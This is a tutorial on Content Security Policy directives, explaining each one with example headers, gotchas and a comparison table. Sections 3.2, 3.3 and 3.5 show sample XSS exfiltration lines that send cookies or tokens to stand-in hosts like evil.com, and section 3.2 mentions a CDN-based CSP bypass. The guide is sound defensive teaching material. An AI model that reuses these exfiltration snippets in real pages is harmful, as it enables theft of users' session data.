# Core CSP Directives: The Paranoid Bouncer’s Guest List

## 1. The Mental Model: The Nightclub Bouncer with a Clipboard

Imagine your web app is an exclusive nightclub. The browser is the **bouncer** standing at the velvet rope, and **Content Security Policy (CSP)** is the **clipboard** you hand the bouncer in an HTTP response header.

Without CSP, the bouncer is basically asleep—any random `<script>`, sketchy tracking pixel, or rogue `<iframe>` can waltz right in, drink your users' `localStorage`, and exfiltrate their session tokens.

With CSP, the bouncer checks **every single resource** against the clipboard before letting it execute or load:
- *"You're a script from `evil-cdn.com`? Not on `script-src`. Kick rocks."*
- *"You're an `<iframe>` trying to embed my banking app on `phishing-site.com`? Not on `frame-ancestors`. Denied."*

> **💡 Aha! #1: CSP is a *browser-enforced* allowlist, not a server firewall.**
> Your server doesn't block the requests—it sends the `Content-Security-Policy` header, and the **user's browser** does the heavy lifting of refusing to run or load anything that violates it.

---

## 2. How CSP Actually Works Under the Hood

When the browser receives an HTTP response with:

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com; object-src 'none'
```

1. **Parsing:** The browser parses the semicolon-separated directives. If a directive appears twice, **the first one wins** (the duplicate is ignored).
2. **Fallback Chain:** If a fetch directive (like `img-src` or `connect-src`) is omitted, the browser falls back to `default-src`.
3. **No `default-src`?:** If `default-src` is *also* omitted, that resource type is **completely unrestricted** (`*`).
4. **Violation:** When something breaks a rule, the browser blocks it, logs a console error, and (if configured) fires a JSON report to `report-to` / `report-uri`.

> **⚠️ Gotcha: `<meta http-equiv="Content-Security-Policy">` is a trap for `frame-ancestors`!**
> You *can* set CSP in an HTML `<meta>` tag, **except** `frame-ancestors`, `report-uri`, and `sandbox` are **silently ignored** in `<meta>` tags. Always send CSP as an **HTTP response header**.

---

## 3. The 7 Core Directives (Deep Dive)

### 3.1 `default-src` — The Safety Net
`default-src` is the fallback for **fetch directives** (`script-src`, `style-src`, `img-src`, `connect-src`, `font-src`, `media-src`, `object-src`, `frame-src`, etc.) when you don't specify them explicitly.

```http
# Lock everything down to same-origin by default, then open specific doors
Content-Security-Policy: default-src 'self'; img-src 'self' https://images.cdn.com
```

> **💡 Aha! #2: `default-src` does NOT cover everything.**
> Non-fetch directives like `frame-ancestors`, `base-uri`, and `form-action` **do not** fall back to `default-src`. If you only set `default-src 'self'`, your app can still be clickjacked unless you explicitly set `frame-ancestors`.

---

### 3.2 `script-src` — The Crown Jewel (XSS Defense)
Controls where JavaScript can be loaded from **and** whether inline scripts (`<script>...</script>`, `onclick="..."`) or `eval()` are allowed.

```http
# Strong modern setup using a cryptographic nonce
Content-Security-Policy: script-src 'nonce-rAnd0m123' 'strict-dynamic'
```

```html
<!-- ✅ Allowed: matches the per-request nonce -->
<script nonce="rAnd0m123">console.log('Legit app boot');</script>

<!-- ❌ Blocked: attacker injected this, doesn't know the nonce -->
<script>fetch('https://evil.com/?c=' + document.cookie)</script>

<!-- ❌ Blocked: inline event handlers are ALWAYS blocked unless 'unsafe-inline' is set -->
<button onclick="doThing()">Click me</button>
```

> **⚠️ Gotcha: `'unsafe-inline'` + `https://cdn.com` = XSS playground.**
> Adding `'unsafe-inline'` defeats most of `script-src`'s XSS protection. Worse, if you whitelist a huge public CDN (like `https://*.googleapis.com` or `https://cdnjs.cloudflare.com`), attackers can load an old AngularJS 1.x library from that CDN and use template injection to bypass your CSP! Use **nonces** or **hashes** instead.

---

### 3.3 `connect-src` — The Outbound Phone Line
Controls where your JavaScript is allowed to send **network requests** via `fetch()`, `XMLHttpRequest`, `WebSocket` (`ws://` / `wss://`), `EventSource`, and `navigator.sendBeacon()`.

```http
Content-Security-Policy: default-src 'self'; connect-src 'self' https://api.myapp.com wss://realtime.myapp.com
```

```javascript
// ✅ Allowed
fetch('https://api.myapp.com/v1/user');

// ❌ Blocked by browser! Throws TypeError: Failed to fetch
fetch('https://evil-exfil.com/steal', { method: 'POST', body: localStorage.token });
```

> **💡 Aha! #3: `connect-src` stops data exfiltration, not just API calls.**
> Even if an attacker somehow runs JS (e.g., via a supply-chain compromise), a tight `connect-src` prevents them from `fetch()`-ing your secrets out to their server. (Though watch out for `img-src` or `window.location` redirects as alternate exfiltration channels!)

---

### 3.4 `style-src` — The Wardrobe Police
Controls stylesheets (`<link rel="stylesheet">`), `<style>` tags, and inline `style="..."` attributes.

```http
Content-Security-Policy: style-src 'self' https://fonts.googleapis.com
```

```html
<!-- ❌ Blocked without 'unsafe-inline' or a nonce/hash -->
<div style="color: red;">Hello</div>
```

> **⚠️ Gotcha: Angular & component libraries love inline styles.**
> Angular's emulated view encapsulation injects `<style>` tags at runtime, and many UI libraries set `style="..."` on elements. If you block inline styles without a nonce, your UI will look like 1996 HTML. Angular supports `CSP_NONCE` injection token so its runtime `<style>` tags automatically get your nonce!

---

### 3.5 `img-src` — The Art Gallery
Controls `<img>`, CSS `background-image: url(...)`, favicons, and `<picture>`.

```http
Content-Security-Policy: img-src 'self' data: https://cdn.myapp.com
```

> **⚠️ Gotcha: `data:` URIs and `img-src *` are sneaky.**
> - Many apps inline small SVGs/PNGs as `data:image/svg+xml;base64,...`, which **requires `data:`** in `img-src` (`'self'` does *not* include `data:`).
> - Leaving `img-src *` lets an attacker exfiltrate data by injecting `<img src="https://evil.com/log?token=...">`!

---

### 3.6 `frame-ancestors` — The Anti-Clickjacking Shield
Controls **who is allowed to embed your site** inside an `<iframe>`, `<frame>`, `<object>`, or `<embed>`. It is the modern replacement for `X-Frame-Options`.

```http
# Nobody can iframe this app (equivalent to X-Frame-Options: DENY)
Content-Security-Policy: frame-ancestors 'none'

# Only your own origin can iframe it (equivalent to X-Frame-Options: SAMEORIGIN)
Content-Security-Policy: frame-ancestors 'self'

# Only specific partner portals can iframe it
Content-Security-Policy: frame-ancestors 'self' https://partner.example.com
```

> **💡 Aha! #4: `frame-ancestors` vs `frame-src`.**
> - `frame-ancestors` = **Who can embed ME?** (protects *your* site from clickjacking).
> - `frame-src` = **Who can I embed?** (protects your users from malicious iframes *inside* your site).

---

### 3.7 `object-src` — The Legacy Plugin Killer
Controls `<object>`, `<embed>`, and `<applet>` (Flash, Java applets, PDFs rendered via plugins).

```http
Content-Security-Policy: object-src 'none'
```

> **⚠️ Gotcha: Always set `object-src 'none'`.**
> Even if you have a rock-solid `script-src`, forgetting `object-src 'none'` (when `default-src` is loose) can let attackers embed malicious Flash/PDF/plugin payloads that execute script in your origin. Setting `object-src 'none'` is one of the highest-ROI, zero-downside CSP rules you can write.

---

## 4. Quick Comparison Table

| Directive | Controls | Falls back to `default-src`? | Classic Dev Trap |
| :--- | :--- | :---: | :--- |
| **`default-src`** | Fallback for fetch directives | N/A | Thinking it covers `frame-ancestors` or `base-uri` |
| **`script-src`** | JS files, `<script>`, `eval()`, `onclick` | ✅ Yes | Using `'unsafe-inline'` or whitelisting huge CDNs |
| **`connect-src`** | `fetch`, `XHR`, `WebSocket`, `sendBeacon` | ✅ Yes | Forgetting `wss://` for WebSockets |
| **`style-src`** | CSS files, `<style>`, `style="..."` | ✅ Yes | Breaking Angular/UI-lib runtime styles without `CSP_NONCE` |
| **`img-src`** | `<img>`, CSS `url()`, favicons | ✅ Yes | Forgetting `data:` for inline SVGs, or leaving `*` open |
| **`frame-ancestors`** | Who can `<iframe>` **your** site | ❌ **No** | Putting it in a `<meta>` tag (silently ignored!) |
| **`object-src`** | `<object>`, `<embed>`, `<applet>` | ✅ Yes | Leaving it unset when `default-src` isn't `'none'` |
